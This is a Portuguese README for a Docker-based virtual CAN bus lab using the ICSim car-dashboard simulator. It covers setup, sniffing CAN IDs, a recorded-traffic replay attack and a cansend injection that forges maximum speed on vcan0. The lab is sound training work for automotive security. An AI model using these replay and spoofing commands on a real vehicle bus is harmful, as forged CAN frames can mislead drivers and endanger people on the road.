# Ambiente CAN Virtual + ICSim (Docker)

## Setup

```bash
xhost +local:
docker compose build
docker compose up -d
```

## Entrar no container

```bash
docker compose exec can-dev bash
```

## Testar vcan0

```bash
candump vcan0
cansend vcan0 123#DEADBEEF   # em outro terminal
```

## Rodar o ICSim (seed fixa: definida em ICSIM_SEED no compose)

```bash
icsim vcan0      # terminal 1 — painel
controls -X vcan0   # terminal 2 — controle (setas do teclado)
```

## Sniffing / mapear IDs

```bash
cansniffer vcan0
```
Aciona algo no `controls` e observa qual ID muda continuamente.

## Replay attack

```bash
candump -l vcan0                          # grava (Ctrl+C pra parar)
canplayer -I candump-<timestamp>.log      # reproduz
```

## Injection / spoofing

```bash
cansend vcan0 6E8#0000000000FFFF00   # exemplo (seed 1000): forjar velocidade máxima
```
Ou 
```bash
python3 max-speed.py
```
## Parar

```bash
docker compose down
xhost -local:
```